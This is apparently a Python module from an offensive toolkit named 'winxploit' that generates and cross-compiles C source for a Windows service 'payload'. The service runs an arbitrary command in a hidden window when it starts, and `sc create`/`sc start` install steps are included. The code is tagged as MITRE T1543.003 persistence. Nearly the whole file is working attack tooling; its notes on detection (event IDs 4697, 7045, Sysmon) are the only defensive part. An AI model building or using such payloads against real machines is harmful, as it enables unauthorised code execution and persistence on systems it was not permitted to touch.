"""
winxploit.payload.templates.service_exe - Windows Service Binary Generator
============================================================================

Generates C source code for a Windows service executable that:

1. Registers with the Service Control Manager (SCM).
2. Executes a specified command on service start.
3. Reports ``SERVICE_RUNNING`` status to the SCM.
4. Optionally stops itself after command execution.

The generated source must be compiled with MinGW::

    x86_64-w64-mingw32-gcc -o service.exe service.c
    i686-w64-mingw32-gcc -o service.exe service.c

Detection surface:
    - Service binaries with ``WinExec`` / ``CreateProcess`` in ``ServiceMain``
      are suspicious to AV heuristics.
    - Service creation (``sc create``) is logged in the Security Event Log
      (Event ID 4697) and System Event Log (Event ID 7045).
    - Sysmon Event ID 6 (Driver Loaded) and Event ID 1 capture service
      binary execution.

MITRE ATT&CK: T1543.003 (Create or Modify System Process: Windows Service)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
import shutil
import subprocess
import tempfile
from pathlib import Path

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# C source generation
# ---------------------------------------------------------------------------


def generate_service_source(
    command: str,
    service_name: str = "WinxploitSvc",
    *,
    stop_after_exec: bool = True,
) -> str:
    """Generate C source for a Windows service that executes *command*.

    The generated service binary:

    - Registers ``ServiceMain`` with the SCM via ``StartServiceCtrlDispatcher``.
    - Sets the service status to ``SERVICE_START_PENDING``, then
      ``SERVICE_RUNNING``.
    - Executes the command via ``CreateProcess`` with a hidden window.
    - If *stop_after_exec* is ``True``, sets ``SERVICE_STOPPED`` after
      the command process exits.
    - Handles ``SERVICE_CONTROL_STOP`` and ``SERVICE_CONTROL_SHUTDOWN``
      control codes gracefully.

    Args:
        command:         The command to execute when the service starts.
        service_name:    The internal service name for SCM registration
                         (default ``"WinxploitSvc"``).
        stop_after_exec: If ``True``, the service stops itself after
                         command execution completes (default ``True``).

    Returns:
        C source code as a string.
    """
    escaped_cmd = command.replace("\\", "\\\\").replace('"', '\\"')
    escaped_name = service_name.replace("\\", "\\\\").replace('"', '\\"')
    stop_block = _generate_stop_block() if stop_after_exec else ""

    return f"""\
/*
 * Winxploit Service Payload
 *
 * A Windows service executable that runs a command on service start.
 *
 * Compile (x64):
 *   x86_64-w64-mingw32-gcc -o service.exe service.c
 *
 * Compile (x86):
 *   i686-w64-mingw32-gcc -o service.exe service.c
 *
 * Install:
 *   sc create {escaped_name} binPath= "C:\\\\path\\\\to\\\\service.exe"
 *   sc start {escaped_name}
 *
 * Remove:
 *   sc stop {escaped_name}
 *   sc delete {escaped_name}
 */

#include <windows.h>

#define SERVICE_NAME "{escaped_name}"
#define PAYLOAD_CMD  "cmd /c {escaped_cmd}"

/* Global service status variables */
static SERVICE_STATUS        g_ServiceStatus;
static SERVICE_STATUS_HANDLE g_StatusHandle = NULL;
static HANDLE                g_StopEvent    = NULL;

/* Forward declarations */
VOID WINAPI ServiceMain(DWORD argc, LPTSTR *argv);
VOID WINAPI ServiceCtrlHandler(DWORD ctrlCode);
DWORD WINAPI ExecutePayload(LPVOID lpParam);

int main(int argc, char *argv[])
{{
    SERVICE_TABLE_ENTRY serviceTable[] = {{
        {{ SERVICE_NAME, (LPSERVICE_MAIN_FUNCTION)ServiceMain }},
        {{ NULL, NULL }}
    }};

    if (!StartServiceCtrlDispatcher(serviceTable))
    {{
        /* If we are not running as a service, execute directly */
        STARTUPINFO si;
        PROCESS_INFORMATION pi;
        ZeroMemory(&si, sizeof(si));
        si.cb = sizeof(si);
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = SW_HIDE;
        ZeroMemory(&pi, sizeof(pi));

        CreateProcess(NULL, PAYLOAD_CMD, NULL, NULL, FALSE,
                      CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
        if (pi.hProcess)
        {{
            WaitForSingleObject(pi.hProcess, INFINITE);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }}
    }}

    return 0;
}}

VOID WINAPI ServiceMain(DWORD argc, LPTSTR *argv)
{{
    /* Register the control handler */
    g_StatusHandle = RegisterServiceCtrlHandler(SERVICE_NAME, ServiceCtrlHandler);
    if (g_StatusHandle == NULL)
        return;

    /* Set initial status: START_PENDING */
    ZeroMemory(&g_ServiceStatus, sizeof(g_ServiceStatus));
    g_ServiceStatus.dwServiceType             = SERVICE_WIN32_OWN_PROCESS;
    g_ServiceStatus.dwCurrentState            = SERVICE_START_PENDING;
    g_ServiceStatus.dwControlsAccepted        = 0;
    g_ServiceStatus.dwWin32ExitCode           = 0;
    g_ServiceStatus.dwServiceSpecificExitCode = 0;
    g_ServiceStatus.dwCheckPoint              = 0;
    g_ServiceStatus.dwWaitHint                = 3000;
    SetServiceStatus(g_StatusHandle, &g_ServiceStatus);

    /* Create the stop event */
    g_StopEvent = CreateEvent(NULL, TRUE, FALSE, NULL);
    if (g_StopEvent == NULL)
    {{
        g_ServiceStatus.dwCurrentState  = SERVICE_STOPPED;
        g_ServiceStatus.dwWin32ExitCode = GetLastError();
        SetServiceStatus(g_StatusHandle, &g_ServiceStatus);
        return;
    }}

    /* Report SERVICE_RUNNING */
    g_ServiceStatus.dwCurrentState    = SERVICE_RUNNING;
    g_ServiceStatus.dwControlsAccepted = SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN;
    g_ServiceStatus.dwCheckPoint      = 0;
    g_ServiceStatus.dwWaitHint        = 0;
    SetServiceStatus(g_StatusHandle, &g_ServiceStatus);

    /* Execute the payload in a separate thread */
    HANDLE hThread = CreateThread(NULL, 0, ExecutePayload, NULL, 0, NULL);
    if (hThread)
        CloseHandle(hThread);

    /* Wait for the stop signal */
    WaitForSingleObject(g_StopEvent, INFINITE);

    /* Cleanup and report stopped */
    CloseHandle(g_StopEvent);
    g_ServiceStatus.dwCurrentState = SERVICE_STOPPED;
    SetServiceStatus(g_StatusHandle, &g_ServiceStatus);
}}

VOID WINAPI ServiceCtrlHandler(DWORD ctrlCode)
{{
    switch (ctrlCode)
    {{
    case SERVICE_CONTROL_STOP:
    case SERVICE_CONTROL_SHUTDOWN:
        if (g_ServiceStatus.dwCurrentState != SERVICE_RUNNING)
            break;

        g_ServiceStatus.dwCurrentState  = SERVICE_STOP_PENDING;
        g_ServiceStatus.dwWin32ExitCode = 0;
        g_ServiceStatus.dwCheckPoint    = 4;
        g_ServiceStatus.dwWaitHint      = 0;
        SetServiceStatus(g_StatusHandle, &g_ServiceStatus);

        SetEvent(g_StopEvent);
        break;

    default:
        break;
    }}
}}

DWORD WINAPI ExecutePayload(LPVOID lpParam)
{{
    STARTUPINFO si;
    PROCESS_INFORMATION pi;

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    ZeroMemory(&pi, sizeof(pi));

    if (CreateProcess(NULL, PAYLOAD_CMD, NULL, NULL, FALSE,
                      CREATE_NO_WINDOW, NULL, NULL, &si, &pi))
    {{
        WaitForSingleObject(pi.hProcess, INFINITE);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }}
{stop_block}
    return 0;
}}
"""


def _generate_stop_block() -> str:
    """Return the C code block that signals the service to stop."""
    return """\

    /* Signal the service to stop after payload execution */
    if (g_StopEvent)
        SetEvent(g_StopEvent);
"""


# ---------------------------------------------------------------------------
# Compilation helper
# ---------------------------------------------------------------------------


def compile_service_exe(
    source: str,
    output: Path,
    arch: str = "x64",
) -> Path | None:
    """Compile C source into a Windows service executable using MinGW.

    Requires ``x86_64-w64-mingw32-gcc`` (for x64) or
    ``i686-w64-mingw32-gcc`` (for x86) to be installed and on ``$PATH``.

    Args:
        source: C source code string.
        output: Path where the compiled executable will be written.
        arch:   Target architecture (``"x64"`` or ``"x86"``).

    Returns:
        The *output* path on success, or ``None`` if the compiler
        is not available or compilation fails.
    """
    compiler = (
        "x86_64-w64-mingw32-gcc" if arch == "x64"
        else "i686-w64-mingw32-gcc"
    )

    if shutil.which(compiler) is None:
        logger.warning(
            "Cross-compiler '%s' not found on PATH; cannot compile service EXE",
            compiler,
        )
        return None

    with tempfile.NamedTemporaryFile(
        mode="w", suffix=".c", delete=False
    ) as src_file:
        src_file.write(source)
        src_path = Path(src_file.name)

    try:
        result = subprocess.run(
            [compiler, "-o", str(output), str(src_path), "-ladvapi32"],
            capture_output=True,
            text=True,
            timeout=30,
        )
        if result.returncode != 0:
            logger.error("Service EXE compilation failed: %s", result.stderr)
            return None
        logger.info("Service EXE compiled successfully: %s", output)
        return output
    except subprocess.TimeoutExpired:
        logger.error("Service EXE compilation timed out")
        return None
    except OSError as exc:
        logger.error("Service EXE compilation error: %s", exc)
        return None
    finally:
        src_path.unlink(missing_ok=True)
